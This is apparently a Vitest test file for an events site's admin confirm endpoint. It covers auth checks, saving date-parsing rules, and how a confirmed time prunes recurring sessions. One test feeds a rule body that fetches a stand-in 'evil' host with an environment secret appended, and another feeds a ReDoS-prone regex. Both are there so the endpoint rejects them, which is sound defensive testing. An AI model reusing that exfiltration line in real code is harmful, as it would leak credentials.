import { describe, it, expect, vi, beforeEach } from "vitest";

const db = await vi.hoisted(async () => {
  const { fakeSupabase } = await import("./helpers/supabase-fake");
  return fakeSupabase();
});
vi.mock("@/lib/admin/supabase-admin", () => ({ getAdminSupabase: () => db.client }));

// requireAdmin exercised in its own suite; mock here.
const requireAdmin = vi.fn<(request: Request) => Promise<AdminCheck>>();
vi.mock("@/lib/admin/require-admin", () => ({
  requireAdmin: (request: Request) => requireAdmin(request),
}));

import { POST } from "@/app/admin/api/confirm/route";
import type { AdminCheck } from "@/lib/admin/require-admin";

const pending = {
  id: "e1",
  review_status: "needs_review",
  start_time: "2026-05-01T00:00:00Z",
};
const event = () => db.rows("events")[0];
const rules = () => db.rows("date_format_rules");

beforeEach(() => {
  vi.clearAllMocks();
  db.reset({ events: [pending], date_format_rules: [] });
  requireAdmin.mockResolvedValue({ ok: true, email: "admin@example.com" });
});

function makeRequest(body: unknown): Request {
  return new Request("https://sgtoday.sg/admin/api/confirm", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
}

const safeRule = {
  source: "sistic",
  pattern_name: "test",
  regex_pattern: "(\\d{4})",
  extract_function: "return { start_date: text.slice(0, 10) };",
};

describe("POST /admin/api/confirm", () => {
  it("returns 401 and writes nothing when unauthenticated", async () => {
    requireAdmin.mockResolvedValueOnce({
      ok: false,
      response: new Response(JSON.stringify({ error: "unauthorized" }), { status: 401 }),
    });
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(401);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("rejects an unsafe rule body (H2: isRuleBodySafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: {
          ...safeRule,
          extract_function: "return fetch('https://evil/'+globalThis.process.env.KEY);",
        },
      }),
    );
    expect(res.status).toBe(400);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("rejects a ReDoS-prone regex_pattern (H3: isRegexPatternSafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: { ...safeRule, regex_pattern: "(a|a)*$" },
      }),
    );
    expect(res.status).toBe(400);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("inserts a safe rule body", async () => {
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(200);
    expect(event()).toMatchObject({ review_status: "confirmed" });
    expect(rules()).toHaveLength(1);
    expect(rules()[0]).toMatchObject({
      source: "sistic",
      pattern_name: "test",
      regex_pattern: safeRule.regex_pattern,
      extract_logic: safeRule.extract_function,
      is_active: true,
      auto_generated: false,
    });
  });

  it("updates the event without a rule when saveRule is false", async () => {
    const res = await POST(
      makeRequest({ eventId: "e1", startTime: "2026-05-01T10:00:00Z", saveRule: false }),
    );
    expect(res.status).toBe(200);
    expect(event()).toMatchObject({
      review_status: "confirmed",
      start_time: "2026-05-01T10:00:00Z",
    });
    expect(rules()).toEqual([]);
  });
});

/**
 * #401: no later scrape moves a confirmed time, so what the operator saves here is what
 * the site shows until the event is over. The site lists a recurring event by its
 * sessions, and its own time only fills in a clock that a session lacks.
 */
describe("the time that a confirm leaves behind", () => {
  const confirm = (startTime: string | null, endTime: string | null = null) =>
    POST(makeRequest({ eventId: "e1", startTime, endTime, saveRule: false, rule: null }));
  const sessions = () =>
    db.rows("event_occurrences").map((o) => `${o.event_id} ${o.date} ${o.start_time}`);
  const store = (...stored: [date: string, start_time: string | null][]) =>
    db.reset({
      events: [{ ...pending, end_time: "2026-05-15T14:00:00Z", is_recurring: true }],
      event_occurrences: [
        ...stored.map(([date, start_time]) => ({ event_id: "e1", date, start_time })),
        { event_id: "e2", date: "2026-05-01", start_time: "09:00:00" },
      ],
      date_format_rules: [],
    });
  const OTHER = "e2 2026-05-01 09:00:00";

  it("is the stored one when the form was saved empty, its end too", async () => {
    store(["2026-05-08", "19:30:00"]);

    expect((await confirm(null)).status).toBe(200);

    expect(event()).toMatchObject({
      review_status: "confirmed",
      start_time: pending.start_time,
      end_time: "2026-05-15T14:00:00Z",
      is_recurring: true,
    });
    expect(sessions()).toEqual(["e1 2026-05-08 19:30:00", OTHER]);
  });

  it("clears the end when a start was given without one", async () => {
    store();
    await confirm("2026-05-01T19:30:00+08:00");
    expect(event().end_time).toBeNull();
  });

  it.each<[string, [string, string | null][], string | null, string | null]>([
    [
      "start at it",
      [
        ["2026-05-01", "19:30:00"],
        ["2026-05-08", "19:30:00"],
      ],
      "2026-05-01T19:30:00+08:00",
      null,
    ],
    ["have no clock", [["2026-05-01", null]], "2026-05-01T19:30:00+08:00", null],
    [
      "have a clock, when it has none",
      [["2026-05-01", "14:00:00"]],
      "2026-05-01T00:00:00+08:00",
      null,
    ],
    [
      "have a second show that day",
      [
        ["2026-05-01", "14:00:00"],
        ["2026-05-01", "19:30:00"],
      ],
      "2026-05-01T19:30:00+08:00",
      "2026-05-01T22:00:00+08:00",
    ],
    ["lie within a new end", [["2026-05-08", "19:30:00"]], null, "2026-05-08T22:00:00+08:00"],
  ])("keeps the sessions that %s", async (_, stored, start, end) => {
    store(...stored);

    expect((await confirm(start, end)).status).toBe(200);

    expect(event().is_recurring).toBe(true);
    expect(sessions()).toHaveLength(stored.length + 1);
  });

  it.each<[string, [string, string | null][], string | null, string | null]>([
    ["start on another day", [["2026-05-02", "19:30:00"]], "2026-05-01T19:30:00+08:00", null],
    ["start at another hour", [["2026-05-01", "08:00:00"]], "2026-05-01T19:30:00+08:00", null],
    ["are all after a new end", [["2026-05-08", null]], null, "2026-05-01T22:00:00+08:00"],
  ])("removes the sessions that %s, and lists the event by its own time", async (...args) => {
    const [, stored, start, end] = args;
    store(...stored);

    expect((await confirm(start, end)).status).toBe(200);

    expect(event()).toMatchObject({ review_status: "confirmed", is_recurring: false });
    expect(sessions()).toEqual([OTHER]);
  });

  it("removes only the sessions before it and after its end, when one starts at it", async () => {
    store(
      ["2026-04-24", "19:30:00"],
      ["2026-05-01", "19:30:00"],
      ["2026-05-08", "19:30:00"],
      ["2026-05-15", "19:30:00"],
    );

    await confirm("2026-05-01T19:30:00+08:00", "2026-05-08T22:00:00+08:00");

    expect(event().is_recurring).toBe(true);
    expect(sessions()).toEqual(["e1 2026-05-01 19:30:00", "e1 2026-05-08 19:30:00", OTHER]);
  });

  // The site lists such an event on no day.
  it("takes the recurring mark off an event without a session", async () => {
    store();
    await confirm("2026-05-01T19:30:00+08:00");
    expect(event().is_recurring).toBe(false);
  });

  it("changes nothing when the sessions cannot be read", async () => {
    store(["2026-05-02", "19:30:00"]);
    db.fault = (r) =>
      r.table === "event_occurrences" ? { error: { message: "statement timeout" } } : undefined;

    const res = await confirm("2026-05-01T19:30:00+08:00");

    expect(res.status).toBe(500);
    expect(await res.json()).toEqual({
      error: "event not updated: its sessions could not be read (statement timeout)",
    });
    expect(event().review_status).toBe("needs_review");
  });

  it("says so when the old sessions could not be removed, and removes them on a retry", async () => {
    store(["2026-05-02", "19:30:00"]);
    db.fault = (r) => (r.op === "delete" ? { error: { message: "statement timeout" } } : undefined);

    const res = await confirm("2026-05-01T19:30:00+08:00");
    expect(res.status).toBe(500);
    expect(await res.json()).toEqual({
      error: "event confirmed, but its old sessions were not removed: statement timeout",
    });

    db.fault = undefined;
    expect((await confirm("2026-05-01T19:30:00+08:00")).status).toBe(200);
    expect(sessions()).toEqual([OTHER]);
  });
});
